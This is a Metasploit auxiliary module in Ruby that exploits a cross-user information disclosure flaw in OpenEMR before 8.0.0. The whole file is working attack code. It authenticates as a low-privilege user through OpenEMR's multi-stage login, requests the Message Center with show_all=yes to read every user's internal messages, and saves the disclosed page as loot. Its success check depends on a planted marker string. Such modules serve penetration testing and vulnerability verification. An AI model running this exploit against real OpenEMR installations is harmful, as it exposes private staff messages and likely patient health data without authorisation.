##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message Center Cross-User Disclosure via show_all',
        'Description' => %q{
          Broken access control / information disclosure (CWE-639) in OpenEMR prior to 8.0.0.
          interface/main/messages/messages.php passes the GET parameter show_all directly to
          getPnotesByUser(); show_all=yes matches assigned_to LIKE '_%' (all users) with no
          admin ACL check on the data fetch (the admin/super check only hides the Show All
          link). Any authenticated user can read every user's internal messages via
          messages.php?show_all=yes.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'         # module amender
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25220']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default'])
      ]
    )
  end

  def site
    datastore['SITE']
  end

  # Stage A: seed the PHP session by hitting the login screen, then stage B: POST the
  # credentials, then stage C (OpenEMR 7.0.3+): fetch the token_main redirect to finalize.
  def login
    cookies = nil

    # Stage A: seed the PHP session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => site }
    )
    unless res
      print_error('No response seeding the login screen (host down?).')
      return nil
    end
    cookies = res.get_cookies

    # Stage B: POST credentials
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => site,
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response to the login POST.')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    # Detect failure by redirect/body markers, never by status code alone.
    if location.include?('login_screen.php') || body.include?('login_screen.php') ||
       body.include?('error=1') || location.include?('error=1')
      print_error('Authentication failed (redirected back to login screen).')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected HTTP response to login (#{res.code}).")
      return nil
    end

    # Refresh cookies (session id rotates after auth).
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    # Stage C: two-phase login finalize (OpenEMR 7.0.3+): follow token_main redirect.
    unless location.include?('token_main')
      print_error('Login did not return the expected token_main redirect; cannot finalize session.')
      return nil
    end

    final_uri = location
    # Normalize the Location to a request URI we can fetch with the HttpClient.
    if final_uri =~ %r{^https?://}i
      begin
        final_uri = URI(final_uri).request_uri
      rescue StandardError
        final_uri = location
      end
    end

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => final_uri,
      'cookie' => cookies
    )
    unless res
      print_error('No response finalizing the token_main session.')
      return nil
    end

    fin_body = res.body.to_s
    if fin_body.include?('login_screen.php') || fin_body.include?('Site ID is missing') ||
       fin_body.downcase.include?('session timeout')
      print_error('Session finalization failed (timeout/relogin page returned).')
      return nil
    end

    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.nil? || new_cookies.empty?

    print_good('Authenticated and session finalized (token_main).')
    cookies
  end

  def run
    print_status("Authenticating to OpenEMR at #{full_uri(normalize_uri(target_uri.path))} as '#{datastore['USERNAME']}' (site: #{site})")
    cookies = login
    return unless cookies

    marker = 'AMNDRLEAKx7'
    fail_markers = ['login_screen.php', 'authentication', 'Site ID is missing']

    print_status('Requesting Message Center with show_all=yes (cross-user disclosure probe)...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'messages', 'messages.php'),
      'cookie' => cookies,
      'vars_get' => {
        'show_all' => 'yes',
        'site' => site
      }
    )

    unless res
      print_error('No response from messages.php (show_all=yes).')
      return
    end

    body = res.body.to_s

    # Failure detection: never confirm on status code alone.
    if body.include?('Site ID is missing')
      print_error("Site ID missing from session data -- supply the correct SITE (got '#{site}').")
      return
    end

    if body.include?('login_screen.php') || body.downcase.include?('session timeout')
      print_error('Session expired / redirected to login during the exploit request.')
      return
    end

    fail_markers.each do |fm|
      if body.downcase.include?(fm.downcase)
        print_error("Failure marker present in response: #{fm}")
        return
      end
    end

    unless body.include?(marker)
      print_error("Confirm marker '#{marker}' not found -- target not vulnerable or no cross-user message present.")
      return
    end

    print_good("Vulnerable! Cross-user message disclosure confirmed via messages.php?show_all=yes.")
    print_good("Disclosed admin-owned Message Center marker: #{marker}")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Message Center Cross-User Disclosure (show_all)',
      refs: references,
      info: "Low-privileged user '#{datastore['USERNAME']}' read another user's internal message (marker #{marker})"
    )

    path = store_loot(
      'openemr.message_center.disclosure',
      'text/html',
      rhost,
      body,
      'openemr_message_center_show_all.html',
      'OpenEMR cross-user Message Center disclosure (show_all=yes)'
    )
    print_good("Disclosed message content saved to: #{path}")
  end
end